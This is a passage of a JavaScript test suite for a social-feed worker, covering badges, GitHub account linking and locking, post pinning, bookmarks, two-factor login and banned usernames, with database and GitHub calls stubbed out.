import test, { beforeEach } from "node:test";
import assert from "node:assert/strict";
import { createHash, createHmac } from "node:crypto";

import worker, {
  BADGE_ORDER,
  BADGE_PRIORITY,
  banUser,
  bootstrapOwner,
  clearWordListCache,
  clientIp,
  deleteChatMessage,
  getChat,
  resetChatLimits,
  sendChat,
  computeBadges,
  createPost,
  createReply,
  deleteAccount,
  deletePost,
  deleteReply,
  getState,
  githubLogin,
  grantBadge,
  hasBlockedContent,
  hashPasscode,
  isReservedHandle,
  linkGithub,
  loginOrRegister,
  logout,
  markDmsRead,
  normalizeForFilter,
  parseExtraBadges,
  passcodeNeedsRehash,
  pinPost,
  resetStateCache,
  sendDm,
  resolveAppeal,
  setMod,
  submitAppeal,
  suspendUser,
  toggleBookmark,
  toggleFriend,
  unbanUsername,
  unsuspendUser,
  unsafeProgramCode,
  updateProfile,
  verifyPasscode,
  verifyTotp,
  totpBackupCodes,
  totpCode,
  hashBackupCode,
  consumeBackupCode,
  yankPost,
} from "./worker.js";

// every case starts with a cold shared feed, so one test can never be served
// another test's cached snapshot; the chat room starts cold the same way
beforeEach(() => {
  resetStateCache();
  resetChatLimits();
});

// The relay fetches its curated word lists at runtime. Tests never touch the
// network: this stub fails fast and the loader fails open. The list tests
// install their own stub and clear the isolate cache first.
globalThis.fetch = async () => {
  throw new Error("network disabled in tests");
};

const BLANKET_LIST =
  "https://raw.githubusercontent.com/BurntRouter/filtered-word-lists/master/worldfilter_blanketbanned";
const STANDALONE_LIST =
  "https://raw.githubusercontent.com/BurntRouter/filtered-word-lists/master/wordfilter_onlyifstandalone";

/** Answer the two list URLs with the given lines; restore afterwards. */
function stubWordLists({ blanket = [], standalone = [], fail = false } = {}) {
  const previous = globalThis.fetch;
  const calls = [];
  globalThis.fetch = async (url) => {
    calls.push(String(url));
    if (fail) throw new Error("github unreachable");
    if (String(url) === BLANKET_LIST) {
      return new Response(blanket.join("\n"), { status: 200 });
    }
    if (String(url) === STANDALONE_LIST) {
      return new Response(standalone.join("\n"), { status: 200 });
    }
    throw new Error(`unexpected fetch ${url}`);
  };
  clearWordListCache();
  return {
    calls,
    restore() {
      clearWordListCache();
      globalThis.fetch = previous;
    },
  };
}

const operator = (fields = {}) => ({
  id: 1,
  is_owner: 0,
  github_id: null,
  extra_badges: "",
  ...fields,
});

const stats = (fields = {}) => ({
  program: 0,
  ascii: 0,
  animated: 0,
  random: 0,
  yanks_given: 0,
  friends: 0,
  yanks_received: 0,
  ...fields,
});

test("identity and early badges", () => {
  assert.deepEqual(computeBadges(operator({ id: 1, is_owner: 1, github_id: 7 })), [
    "owner",
    "gh",
  ]);
  assert.ok(!computeBadges(operator({ id: 26, github_id: 7 })).includes("early"));
  assert.ok(computeBadges(operator({ id: 25, github_id: 7 })).includes("early"));
  // a passcode-only row holds no slot however early it registered
  assert.ok(!computeBadges(operator({ id: 25 })).includes("early"));
});

test("early belongs to the first 25 non-owner accounts", () => {
  const earlyIds = new Set(Array.from({ length: 25 }, (_, index) => index + 2));
  const badges = (fields) => computeBadges(operator(fields), {}, earlyIds);
  assert.ok(!badges({ id: 1, is_owner: 1, github_id: 7 }).includes("early"));
  assert.ok(badges({ id: 26, github_id: 7 }).includes("early"));
  assert.ok(!badges({ id: 27, github_id: 7 }).includes("early"));
  assert.ok(!badges({ id: 3, is_owner: 1, github_id: 7 }).includes("early"));
});

test("starter badges honor their exact thresholds", () => {
  assert.ok(!computeBadges(operator(), stats({ program: 2 })).includes("coder"));
  assert.ok(computeBadges(operator(), stats({ program: 3 })).includes("coder"));
  assert.ok(!computeBadges(operator(), stats({ ascii: 1 })).includes("artist"));
  assert.ok(computeBadges(operator(), stats({ ascii: 2 })).includes("artist"));
  assert.ok(!computeBadges(operator(), stats({ yanks_given: 9 })).includes("yanker"));
  assert.ok(computeBadges(operator(), stats({ yanks_given: 10 })).includes("yanker"));
  assert.ok(!computeBadges(operator(), stats({ friends: 2 })).includes("social"));
  assert.ok(computeBadges(operator(), stats({ friends: 3 })).includes("social"));
  assert.ok(
    !computeBadges(operator(), stats({ yanks_received: 4 })).includes("yanked"),
  );
  assert.ok(
    computeBadges(operator(), stats({ yanks_received: 5 })).includes("yanked"),
  );
});

test("polymath requires program, ascii and random", () => {
  assert.ok(
    !computeBadges(operator(), stats({ program: 1, ascii: 1 })).includes("polymath"),
  );
  assert.ok(
    computeBadges(operator(), stats({ program: 1, ascii: 1, random: 1 })).includes(
      "polymath",
    ),
  );
});

test("hard tiers honor their exact thresholds", () => {
  assert.ok(
    !computeBadges(operator(), stats({ program: 14 })).includes("architect"),
  );
  assert.ok(computeBadges(operator(), stats({ program: 15 })).includes("architect"));
  assert.ok(
    !computeBadges(operator(), stats({ animated: 4 })).includes("animator"),
  );
  assert.ok(computeBadges(operator(), stats({ animated: 5 })).includes("animator"));
  assert.ok(
    !computeBadges(operator(), stats({ yanks_given: 29 })).includes("curator"),
  );
  assert.ok(computeBadges(operator(), stats({ yanks_given: 30 })).includes("curator"));
});

test("legend needs 1000 yanks received", () => {
  assert.ok(
    !computeBadges(operator(), stats({ yanks_received: 999 })).includes("legend"),
  );
  const earned = computeBadges(operator(), stats({ yanks_received: 1000 }));
  assert.ok(earned.includes("legend"));
  assert.ok(earned.includes("yanked"));
});

test("badges are lowercase, canonical order, extras last", () => {
  const earned = computeBadges(
    operator({ id: 2, github_id: 5, extra_badges: "vip,bug-hunter" }),
    stats({
      program: 15,
      ascii: 2,
      random: 1,
      animated: 5,
      yanks_given: 30,
      yanks_received: 1000,
      friends: 3,
    }),
    new Set([2]),
  );
  // identity flags are not earned: [owner] and [mod] need the row's flags
  const expected = BADGE_ORDER.filter(
    (name) => name !== "owner" && name !== "mod",
  );
  assert.deepEqual(earned, [...expected, "vip", "bug-hunter"]);
  assert.ok(earned.every((name) => name === name.toLowerCase()));
});

test("extras are lowercased, validated and never override earned badges", () => {
  assert.deepEqual(parseExtraBadges("VIP, Bug-Hunter, legend, bad badge, ok_2"), [
    "vip",
    "bug-hunter",
    "ok_2",
  ]);
});

test("priority covers every built-in badge", () => {
  assert.deepEqual(new Set(BADGE_PRIORITY), new Set(BADGE_ORDER));
  assert.deepEqual(BADGE_PRIORITY.slice(0, 2), ["owner", "mod"]);
});

// ------------------------------------------------------------------ linking

const LINK_ENV = {
  TURSO_DB_URL: "libsql://enaid-test.turso.io",
  TURSO_AUTH_TOKEN: "test-token",
  ENAID_SESSION_SECRET: "test-session-secret",
};

/** A valid 7-day relay session token for one user id. */
function sessionToken(userId, secret = LINK_ENV.ENAID_SESSION_SECRET, tv = 0) {
  const expires = Math.floor(Date.now() / 1000) + 3600;
  const payload = `${userId}.${tv}.${expires}`;
  const signature = createHmac("sha256", secret).update(payload).digest("hex");
  return `${payload}.${signature}`;
}

/** Turso pipeline cells, shaped the way runBatch decodes them. */
const intCell = (value) => ({ type: "integer", value: String(value) });
const textCell = (value) => ({ type: "text", value });
const nullCell = () => ({ type: "null" });
const okResult = (cols = [], rows = [], affected = 0, lastInsertRowid = null) => ({
  type: "ok",
  response: {
    result: {
      cols: cols.map((name) => ({ name })),
      rows,
      affected_row_count: affected,
      last_insert_rowid: lastInsertRowid,
    },
  },
});

const LINK_COLUMNS = [
  "id",
  "username",
  "passcode_hash",
  "is_owner",
  "github_id",
  "github_login",
  "extra_badges",
];

/**
 * Stub both GitHub and Turso for one link attempt. `holderId` is the id the
 * github account is already linked to, when it is taken.
 */
function stubLink({
  userId = 7,
  holderId = null,
  login = 4242,
  passcodeHash = "",
} = {}) {
  const state = { githubId: null, githubLogin: "", writes: 0 };
  const previous = globalThis.fetch;
  globalThis.fetch = async (url, init) => {
    if (String(url) === "https://api.github.com/user") {
      return new Response(JSON.stringify({ id: login, login: "HexWitch" }), {
        status: 200,
        headers: { "content-type": "application/json" },
      });
    }
    assert.match(String(url), /\/v2\/pipeline$/);
    const requests = JSON.parse(init.body).requests;
    const results = requests.map((request) => {
      if (request.type !== "execute") return okResult();
      const sql = request.stmt.sql;
      if (sql === "BEGIN" || sql === "COMMIT") return okResult();
      if (sql.includes("FROM users WHERE github_id = ?")) {
        return okResult(["id"], holderId ? [[intCell(holderId)]] : []);
      }
      if (sql.startsWith("UPDATE users SET github_id")) {
        state.writes += 1;
        state.githubId = login;
        state.githubLogin = "hexwitch";
        return okResult();
      }
      if (sql.includes("FROM users WHERE id = ?")) {
        return okResult(
          LINK_COLUMNS,
          [
            [
              intCell(userId),
              textCell("hexwitch"),
              textCell(passcodeHash),
              intCell(0),
              state.githubId ? intCell(state.githubId) : nullCell(),
              textCell(state.githubLogin),
              textCell("VIP"),
            ],
          ],
        );
      }
      return okResult();
    });
    return new Response(JSON.stringify({ results }), {
      status: 200,
      headers: { "content-type": "application/json" },
    });
  };
  return { state, restore: () => (globalThis.fetch = previous) };
}

test("link_github attaches github_id to an existing passcode account", async () => {
  const stub = stubLink({ passcodeHash: await hashPasscode("secret1") });
  try {
    const response = await linkGithub(LINK_ENV, {
      token: sessionToken(7),
      passcode: "secret1",
      access_token: "gho_test_token",
    });
    const data = await response.json();
    assert.equal(response.status, 200);
    assert.equal(data.ok, true);
    assert.equal(data.user.id, 7);
    assert.equal(data.user.username, "hexwitch");
    assert.equal(data.user.github_id, 4242);
    assert.equal(data.user.github_login, "hexwitch");
    assert.ok(data.user.badges.includes("gh"));
    assert.ok(data.user.badges.includes("vip"));
    assert.ok(!("passcode_hash" in data.user));
    assert.ok(data.user.badges.every((name) => name === name.toLowerCase()));
    assert.equal(stub.state.writes, 1);
  } finally {
    stub.restore();
  }
});

test("link_github rejects a github id owned by another account", async () => {
  const stub = stubLink({
    holderId: 9,
    passcodeHash: await hashPasscode("secret1"),
  });
  try {
    const response = await linkGithub(LINK_ENV, {
      token: sessionToken(7),
      passcode: "secret1",
      access_token: "gho_test_token",
    });
    const data = await response.json();
    assert.equal(response.status, 409);
    assert.equal(data.ok, false);
    assert.equal(data.code, "conflict");
    assert.equal(data.error, "GitHub account already linked to another user");
    assert.equal(stub.state.writes, 0);
  } finally {
    stub.restore();
  }
});

test("link_github refuses a forged or missing session", async () => {
  const previous = globalThis.fetch;
  let touched = false;
  globalThis.fetch = async () => {
    touched = true;
    throw new Error("should not reach the network");
  };
  try {
    const response = await linkGithub(LINK_ENV, { access_token: "gho_test_token" });
    const data = await response.json();
    assert.equal(response.status, 401);
    assert.equal(data.code, "auth");
    assert.equal(touched, false);
  } finally {
    globalThis.fetch = previous;
  }
});

// ------------------------------------------------------------ github-only

const USER_COLUMNS = [
  "id",
  "username",
  "passcode_hash",
  "is_owner",
  "github_id",
  "github_login",
  "github_only",
  "extra_badges",
  "is_mod",
  "token_version",
];

function userRowCells({
  id = 7,
  username = "hexwitch",
  passcode_hash = "sha256$salt$digest",
  is_owner = 0,
  github_id = null,
  github_login = "",
  github_only = 0,
  extra_badges = "",
  is_mod = 0,
  token_version = 0,
} = {}) {
  return [
    intCell(id),
    textCell(username),
    textCell(passcode_hash),
    intCell(is_owner),
    github_id == null ? nullCell() : intCell(github_id),
    textCell(github_login),
    intCell(github_only),
    textCell(extra_badges),
    intCell(is_mod),
    intCell(token_version),
  ];
}

/** Turso/GitHub stub: `handle(sql, args)` returns {cols, rows} or {write} */
function tursoStub(handle) {
  const previous = globalThis.fetch;
  const writes = [];
  const reads = [];
  globalThis.fetch = async (url, init) => {
    // an empty curated list keeps the loader quiet without reaching GitHub
    if (String(url) === BLANKET_LIST || String(url) === STANDALONE_LIST) {
      return new Response("", { status: 200 });
    }
    if (String(url) === "https://api.github.com/user") {
      return new Response(JSON.stringify({ id: 4242, login: "HexWitch" }), {
        status: 200,
        headers: { "content-type": "application/json" },
      });
    }
    assert.match(String(url), /\/v2\/pipeline$/);
    const requests = JSON.parse(init.body).requests;
    const results = requests.map((request) => {
      if (request.type !== "execute") return okResult();
      const sql = request.stmt.sql;
      if (sql === "BEGIN" || sql === "COMMIT") return okResult();
      const args = (request.stmt.args || []).map((cell) => cell.value ?? null);
      const result = handle(sql, args);
      if (!result) return okResult();
      if (result.write) {
        writes.push({ sql, args });
        // a stub write means one row changed unless it says otherwise
        return okResult(
          [],
          [],
          result.affected ?? 1,
          result.lastInsertRowId ?? null,
        );
      }
      reads.push({ sql, args });
      return okResult(result.cols || [], result.rows || []);
    });
    return new Response(JSON.stringify({ results }), {
      status: 200,
      headers: { "content-type": "application/json" },
    });
  };
  return { writes, reads, restore: () => (globalThis.fetch = previous) };
}

test("passcode login is refused for a github-only account", async () => {
  const stub = tursoStub((sql) => {
    if (sql.includes("FROM banned_usernames")) {
      return { cols: ["username"], rows: [] };
    }
    if (sql.includes("WHERE username = ?")) {
      return {
        cols: USER_COLUMNS,
        rows: [
          userRowCells({ github_id: 4242, github_login: "hexwitch", github_only: 1 }),
        ],
      };
    }
    return null;
  });
  try {
    const response = await loginOrRegister(LINK_ENV, {
      username: "hexwitch",
      passcode: "secret1",
    });
    const data = await response.json();
    assert.equal(response.status, 403);
    assert.equal(data.ok, false);
    assert.equal(data.code, "locked");
    assert.equal(
      data.error,
      "Account is locked to GitHub login. Use [ login with github ].",
    );
    assert.equal(stub.writes.length, 0);
  } finally {
    stub.restore();
  }
});

test("an [owner] with a github id is locked even with the flag off", async () => {
  const stub = tursoStub((sql) => {
    if (sql.includes("FROM banned_usernames")) {
      return { cols: ["username"], rows: [] };
    }
    if (sql.includes("WHERE username = ?")) {
      return {
        cols: USER_COLUMNS,
        rows: [
          userRowCells({
            id: 1,
            username: "orparton",
            is_owner: 1,
            github_id: 4242,
            github_login: "orparton",
            github_only: 0,
          }),
        ],
      };
    }
    return null;
  });
  try {
    const response = await loginOrRegister(LINK_ENV, {
      username: "orparton",
      passcode: "secret1",
    });
    const data = await response.json();
    assert.equal(response.status, 403);
    assert.equal(data.error, "Account is locked to GitHub login. Use [ login with github ].");
  } finally {
    stub.restore();
  }
});

test("update_profile cannot lock a row without a github id", async () => {
  const stub = tursoStub((sql) => {
    if (sql.includes("FROM users WHERE id = ?")) {
      return { cols: USER_COLUMNS, rows: [userRowCells({ github_id: null })] };
    }
    return null;
  });
  try {
    const response = await updateProfile(LINK_ENV, {
      token: sessionToken(7),
      status: "online",
      github_only: 1,
    });
    const data = await response.json();
    assert.equal(response.status, 400);
    assert.match(data.error, /link a github account/);
    assert.equal(stub.writes.length, 0);
  } finally {
    stub.restore();
  }
});

test("update_profile toggles github_only once github is linked", async () => {
  const stored = await hashPasscode("secret1");
  let locked = false;
  const stub = tursoStub((sql, args) => {
    if (sql.includes("FROM users WHERE id = ?")) {
      return {
        cols: USER_COLUMNS,
        rows: [
          userRowCells({
            github_id: 4242,
            github_login: "hexwitch",
            github_only: locked ? 1 : 0,
            passcode_hash: stored,
          }),
        ],
      };
    }
    if (sql.startsWith("UPDATE users")) {
      locked = args[4] === "1";
      return { write: true };
    }
    return null;
  });
  try {
    const response = await updateProfile(LINK_ENV, {
      token: sessionToken(7),
      status: "online",
      github_only: 1,
      passcode: "secret1",
    });
    const data = await response.json();
    assert.equal(response.status, 200);
    assert.equal(data.user.github_only, 1);
    assert.equal(stub.writes.length, 1);
    assert.equal(stub.writes[0].args[4], "1");
  } finally {
    stub.restore();
  }
});

test("enabling the github-only lock without the passcode is refused", async () => {
  const stored = await hashPasscode("secret1");
  const stub = tursoStub((sql) => {
    if (sql.includes("FROM users WHERE id = ?")) {
      return {
        cols: USER_COLUMNS,
        rows: [
          userRowCells({
            github_id: 4242,
            github_login: "hexwitch",
            github_only: 0,
            passcode_hash: stored,
          }),
        ],
      };
    }
    if (sql.startsWith("UPDATE users")) return { write: true };
    return null;
  });
  try {
    const response = await updateProfile(LINK_ENV, {
      token: sessionToken(7),
      status: "online",
      github_only: 1,
    });
    const data = await response.json();
    assert.equal(response.status, 403);
    assert.equal(data.code, "auth");
    assert.equal(stub.writes.length, 0);
  } finally {
    stub.restore();
  }
});

test("github_login auto-locks the [owner] account", async () => {
  const stub = tursoStub((sql) => {
    if (sql.includes("WHERE github_id = ?")) {
      return {
        cols: USER_COLUMNS,
        rows: [
          userRowCells({
            id: 1,
            username: "orparton",
            is_owner: 1,
            github_id: 4242,
            github_login: "orparton",
            github_only: 0,
          }),
        ],
      };
    }
    if (sql.includes("FROM users WHERE id = ?")) {
      return {
        cols: USER_COLUMNS,
        rows: [
          userRowCells({
            id: 1,
            username: "orparton",
            is_owner: 1,
            github_id: 4242,
            github_login: "orparton",
            github_only: 1,
          }),
        ],
      };
    }
    if (sql.startsWith("UPDATE users")) return { write: true };
    return null;
  });
  const request = { headers: { get: () => null } };
  try {
    const response = await githubLogin(
      LINK_ENV,
      { access_token: "gho_test_token" },
      request,
    );
    const data = await response.json();
    assert.equal(response.status, 200);
    assert.equal(data.user.github_only, 1);
    assert.ok(
      stub.writes.some((write) => write.sql.includes("github_only = 1")),
      "the owner row is locked on github sign-in",
    );
  } finally {
    stub.restore();
  }
});

// ---------------------------------------------------------------- pinning

/** Stub a pin request: `pinned` is the post's current state in the fake db. */
function stubPin({ isOwner = true, pinned = 0, missing = false } = {}) {
  let current = pinned;
  const stub = tursoStub((sql, args) => {
    if (sql.includes("FROM users WHERE id = ?")) {
      return {
        cols: USER_COLUMNS,
        rows: [
          userRowCells({
            id: isOwner ? 1 : 7,
            username: isOwner ? "orparton" : "hexwitch",
            is_owner: isOwner ? 1 : 0,
          }),
        ],
      };
    }
    if (sql.includes("FROM posts WHERE id = ?")) {
      if (missing) return { cols: ["id", "is_pinned"], rows: [] };
      return {
        cols: ["id", "is_pinned"],
        rows: [[intCell(Number(args[0])), intCell(current)]],
      };
    }
    if (sql.startsWith("UPDATE posts SET is_pinned = 0 WHERE is_pinned = 1")) {
      current = 0;
      return { write: true };
    }
    if (sql.startsWith("UPDATE posts SET is_pinned = 1")) {
      current = 1;
      return { write: true };
    }
    if (sql.startsWith("UPDATE posts SET is_pinned = 0 WHERE id = ?")) {
      current = 0;
      return { write: true };
    }
    return null;
  });
  return {
    state: {
      get pinned() {
        return current;
      },
      get writes() {
        return stub.writes.map((write) => write.sql);
      },
    },
    stub,
  };
}

test("pin_post is refused for a non-owner session", async () => {
  const { state, stub } = stubPin({ isOwner: false });
  try {
    const response = await pinPost(LINK_ENV, {
      token: sessionToken(7),
      post_id: 3,
    });
    const data = await response.json();
    assert.equal(response.status, 403);
    assert.equal(data.code, "forbidden");
    assert.equal(data.error, "only an [owner] or [mod] can pin a post");
    assert.equal(state.writes.length, 0);
  } finally {
    stub.restore();
  }
});

test("pin_post refuses a forged session before touching turso", async () => {
  const previous = globalThis.fetch;
  let touched = false;
  globalThis.fetch = async () => {
    touched = true;
    throw new Error("should not reach the network");
  };
  try {
    const response = await pinPost(LINK_ENV, { post_id: 3 });
    const data = await response.json();
    assert.equal(response.status, 401);
    assert.equal(data.code, "auth");
    assert.equal(touched, false);
  } finally {
    globalThis.fetch = previous;
  }
});

test("pin_post unpins the previous post before pinning the new one", async () => {
  const { state, stub } = stubPin();
  try {
    const response = await pinPost(LINK_ENV, {
      token: sessionToken(1),
      post_id: 9,
    });
    const data = await response.json();
    assert.equal(response.status, 200);
    assert.equal(data.pinned, 1);
    assert.equal(state.pinned, 1);
    const clear = state.writes.find((sql) =>
      sql.includes("is_pinned = 0 WHERE is_pinned = 1"),
    );
    const pin = state.writes.find((sql) => sql.includes("is_pinned = 1 WHERE id"));
    assert.ok(clear, "every other pin is cleared first");
    assert.ok(pin, "the requested post is pinned");
    assert.ok(
      state.writes.indexOf(clear) < state.writes.indexOf(pin),
      "the clear runs before the pin",
    );
  } finally {
    stub.restore();
  }
});

test("pin_post toggles the pinned post back off", async () => {
  const { state, stub } = stubPin({ pinned: 0 });
  try {
    const first = await pinPost(LINK_ENV, { token: sessionToken(1), post_id: 4 });
    assert.equal((await first.json()).pinned, 1);
    const second = await pinPost(LINK_ENV, { token: sessionToken(1), post_id: 4 });
    assert.equal((await second.json()).pinned, 0);
    assert.equal(state.pinned, 0);
  } finally {
    stub.restore();
  }
});

test("pin_post reports a post that is already gone", async () => {
  const { stub } = stubPin({ missing: true });
  try {
    const response = await pinPost(LINK_ENV, {
      token: sessionToken(1),
      post_id: 999,
    });
    assert.equal(response.status, 404);
  } finally {
    stub.restore();
  }
});

/** A tiny bookmark world: one post, one saved row, keyed by user id. */
function stubBookmarks({ postExists = true, bookmarked = false } = {}) {
  let present = bookmarked;
  const stub = tursoStub((sql, args) => {
    if (sql === "SELECT * FROM users WHERE id = ?") {
      return {
        cols: USER_COLUMNS,
        rows: [userRowCells({ id: Number(args[0]) })],
      };
    }
    if (sql === "SELECT id FROM posts WHERE id = ?") {
      return postExists
        ? { cols: ["id"], rows: [[intCell(Number(args[0]))]] }
        : { cols: ["id"], rows: [] };
    }
    if (sql.startsWith("DELETE FROM post_bookmarks")) {
      const hit = present;
      present = false;
      return { write: true, affected: hit ? 1 : 0 };
    }
    if (sql.startsWith("INSERT INTO post_bookmarks")) {
      present = true;
      return { write: true };
    }
    if (sql.startsWith("SELECT post_id FROM post_bookmarks")) {
      return {
        cols: ["post_id"],
        rows: present ? [[intCell(5)]] : [],
      };
    }
    return null;
  });
  return { stub, isBookmarked: () => present };
}

test("toggle_bookmark adds and then removes a private bookmark", async () => {
  const { stub, isBookmarked } = stubBookmarks();
  try {
    const first = await toggleBookmark(LINK_ENV, {
      token: sessionToken(7),
      post_id: 5,
    });
    const firstData = await first.json();
    assert.equal(first.status, 200);
    assert.equal(firstData.ok, true);
    assert.equal(firstData.bookmarked, true);
    assert.deepEqual(firstData.bookmarked_post_ids, [5]);
    assert.equal(isBookmarked(), true);

    const second = await toggleBookmark(LINK_ENV, {
      token: sessionToken(7),
      post_id: 5,
    });
    const secondData = await second.json();
    assert.equal(secondData.bookmarked, false);
    assert.deepEqual(secondData.bookmarked_post_ids, []);
    assert.equal(isBookmarked(), false);
  } finally {
    stub.restore();
  }
});

test("toggle_bookmark refuses a forged session before touching turso", async () => {
  const previous = globalThis.fetch;
  let touched = false;
  globalThis.fetch = async () => {
    touched = true;
    throw new Error("should not reach the network");
  };
  try {
    const response = await toggleBookmark(LINK_ENV, { post_id: 5 });
    const data = await response.json();
    assert.equal(response.status, 401);
    assert.equal(data.code, "auth");
    assert.equal(touched, false);
  } finally {
    globalThis.fetch = previous;
  }
});

test("toggle_bookmark reports a post that is already gone", async () => {
  const { stub } = stubBookmarks({ postExists: false });
  try {
    const response = await toggleBookmark(LINK_ENV, {
      token: sessionToken(7),
      post_id: 999,
    });
    assert.equal(response.status, 404);
  } finally {
    stub.restore();
  }
});

test("get_state returns only the caller's bookmarked_post_ids", async () => {
  const marks = new Map([[7, [5]], [8, []]]);
  const stub = tursoStub((sql, args) => {
    if (sql.includes("FROM users ORDER BY")) {
      return {
        cols: USER_COLUMNS,
        rows: [
          userRowCells({ id: 7, username: "alice" }),
          userRowCells({ id: 8, username: "bob" }),
        ],
      };
    }
    if (sql === "SELECT * FROM users WHERE id = ?") {
      return {
        cols: USER_COLUMNS,
        rows: [userRowCells({ id: Number(args[0]) })],
      };
    }
    if (sql.startsWith("SELECT post_id FROM post_bookmarks")) {
      return {
        cols: ["post_id"],
        rows: (marks.get(Number(args[0])) || []).map((id) => [intCell(id)]),
      };
    }
    return null;
  });
  try {
    const alice = await getState(LINK_ENV, { token: sessionToken(7) });
    const aliceData = await alice.json();
    assert.deepEqual(aliceData.me.bookmarked_post_ids, [5]);
    // the public users array never carries anybody's private list
    assert.ok(
      aliceData.users.every((user) => user.bookmarked_post_ids === undefined),
    );

    const bob = await getState(LINK_ENV, { token: sessionToken(8) });
    const bobData = await bob.json();
    assert.deepEqual(bobData.me.bookmarked_post_ids, []);
  } finally {
    stub.restore();
  }
});

test("get_state enriches every user with lowercase badges", async () => {
  const int = (value) => ({ type: "integer", value: String(value) });
  const text = (value) => ({ type: "text", value });
  const nul = () => ({ type: "null" });
  const ok = (cols, rows) => ({
    type: "ok",
    response: { result: { cols: cols.map((name) => ({ name })), rows } },
  });

  const previous = globalThis.fetch;
  globalThis.fetch = async (url, init) => {
    assert.match(String(url), /\/v2\/pipeline$/);
    const requests = JSON.parse(init.body).requests;
    const results = requests
      .filter((request) => request.type === "execute")
      .map(({ stmt }) => {
        const sql = stmt.sql;
        if (sql.includes("FROM users ORDER BY")) {
          return ok(
            [
              "id",
              "username",
              "is_owner",
              "github_id",
              "github_login",
              "github_only",
              "extra_badges",
            ],
            [
              [
                int(3),
                text("hexwitch"),
                int(0),
                int(99),
                text("hexwitch-gh"),
                int(1),
                text("VIP, bug-hunter"),
              ],
            ],
          );
        }
        if (sql.includes("is_owner = 0") && sql.includes("github_id > 0")) {
          return ok(["id"], [[int(3)]]);
        }
        if (sql.includes("FROM posts ORDER BY")) return ok(["id"], []);
        if (sql.includes("FROM friendships LIMIT")) return ok(["user_id"], []);
        if (sql.includes("AS animated")) {
          return ok(
            ["user_id", "ascii", "animated", "random", "program"],
            [[int(3), int(0), int(0), int(0), int(4)]],
          );
        }
        if (sql.includes("GROUP BY p.user_id")) {
          return ok(["user_id", "total"], [[int(3), int(1000)]]);
        }
        if (sql.includes("FROM post_yanks y JOIN posts p")) {
          return ok(["user_id", "total"], [[int(3), int(10)]]);
        }
        if (sql.includes("status = 'accepted'")) {
          return ok(["user_id", "total"], [[int(3), int(3)]]);
        }
        return ok([], []);
      });
    return new Response(JSON.stringify({ results }), {
      status: 200,
      headers: { "content-type": "application/json" },
    });
  };

  try {
    const response = await getState({
      TURSO_DB_URL: "libsql://enaid-test.turso.io",
      TURSO_AUTH_TOKEN: "test-token",
    });
    const data = await response.json();
    const user = data.users[0];
    // github identity stays private: only the badge boolean is public
    assert.equal(user.has_github, true);
    assert.equal(user.github_id, undefined);
    assert.equal(user.github_login, undefined);
    assert.equal(user.github_only, undefined);
    assert.equal(user.badge_stats.yanks_received, 1000);
    assert.equal(user.badge_stats.yanks_given, 10);
    assert.equal(user.badge_stats.friends, 3);
    assert.deepEqual(user.badges, [
      "gh",
      "early",
      "coder",
      "yanker",
      "social",
      "yanked",
      "legend",
      "vip",
      "bug-hunter",
    ]);
    assert.ok(user.badges.every((name) => name === name.toLowerCase()));
  } finally {
    globalThis.fetch = previous;
  }
});

test("link_github needs the current passcode, not just a session token", async () => {
  const stub = stubLink({ passcodeHash: await hashPasscode("secret1") });
  try {
    // a stolen session token on its own cannot attach a github identity
    let response = await linkGithub(LINK_ENV, {
      token: sessionToken(7),
      access_token: "gho_test_token",
    });
    assert.equal(response.status, 403);
    assert.equal((await response.json()).code, "auth");
    assert.equal(stub.state.writes, 0);

    // nor can a wrong passcode
    response = await linkGithub(LINK_ENV, {
      token: sessionToken(7),
      passcode: "wrong-one",
      access_token: "gho_test_token",
    });
    assert.equal(response.status, 403);
    assert.equal(stub.state.writes, 0);
  } finally {
    stub.restore();
  }
});

test("github_login still owes the 2fa code when the account has it on", async () => {
  const state = { lastStep: 0 };
  const previous = globalThis.fetch;
  globalThis.fetch = async (url, init) => {
    if (String(url) === "https://api.github.com/user") {
      return new Response(JSON.stringify({ id: 4242, login: "hexwitch" }), {
        status: 200,
        headers: { "content-type": "application/json" },
      });
    }
    const requests = JSON.parse(init.body).requests;
    const results = requests.map((request) => {
      if (request.type !== "execute") return okResult();
      const sql = request.stmt.sql;
      if (sql === "BEGIN" || sql === "COMMIT") return okResult();
      if (sql.includes("FROM users WHERE github_id = ?")) {
        return okResult(TOTP_COLUMNS, [totpCells({ enabled: 1, lastStep: state.lastStep })]);
      }
      if (sql.startsWith("UPDATE users SET totp_last_step")) {
        state.lastStep = Number(request.stmt.args[0].value);
        return okResult([], [], 1);
      }
      return okResult([], [], 1);
    });
    return new Response(JSON.stringify({ results }), {
      status: 200,
      headers: { "content-type": "application/json" },
    });
  };

  const request = { headers: { get: () => null } };
  const step = Math.floor(Date.now() / 1000 / 30);
  const current = await totpCode(TOTP_SECRET, step);
  try {
    const gated = await githubLogin(
      LINK_ENV,
      { access_token: "gho_test_token" },
      request,
    );
    const gatedBody = await gated.json();
    assert.equal(gated.status, 200);
    assert.equal(gatedBody.requires_2fa, true);
    assert.equal(gatedBody.token, undefined);

    const signed = await githubLogin(
      LINK_ENV,
      { access_token: "gho_test_token", totp_code: current },
      request,
    );
    const body = await signed.json();
    assert.equal(signed.status, 200);
    assert.equal(typeof body.token, "string");
    assert.ok(state.lastStep >= step);

    const replay = await githubLogin(
      LINK_ENV,
      { access_token: "gho_test_token", totp_code: current },
      request,
    );
    assert.equal(replay.status, 401);
  } finally {
    globalThis.fetch = previous;
  }
});

// ------------------------------------------------------- banned usernames

test("a banned handle cannot register with a passcode", async () => {
  const stub = tursoStub((sql) => {
    if (sql.includes("FROM banned_usernames WHERE username = ?")) {
      return { cols: ["username"], rows: [[textCell("hexwitch")]] };
    }
    return null;
  });
  try {
    const response = await loginOrRegister(LINK_ENV, {
      username: "HexWitch",
      passcode: "secret1",
    });
    const data = await response.json();
    assert.equal(response.status, 403);
    assert.equal(data.ok, false);
    assert.equal(data.code, "banned");
    assert.equal(data.error, "This username has been permanently banned.");
    assert.equal(stub.writes.length, 0);
  } finally {
    stub.restore();
  }
});

test("a banned handle cannot return through github login", async () => {
  const stub = tursoStub((sql) => {
    if (sql.includes("FROM banned_usernames WHERE username = ?")) {
      return { cols: ["username"], rows: [[textCell("hexwitch")]] };
    }
    return null;
  });
  const request = { headers: { get: () => null } };
  try {
    const response = await githubLogin(
      LINK_ENV,
      { access_token: "gho_test_token" },
      request,
    );
    const data = await response.json();
    assert.equal(response.status, 403);
    assert.equal(data.code, "banned");
    assert.equal(data.error, "This username has been permanently banned.");
  } finally {
    stub.restore();
  }
});

test("ban_user records the lowercase handle before deleting the account", async () => {
  const stub = tursoStub((sql) => {
    if (sql === "SELECT * FROM users WHERE id = ?") {
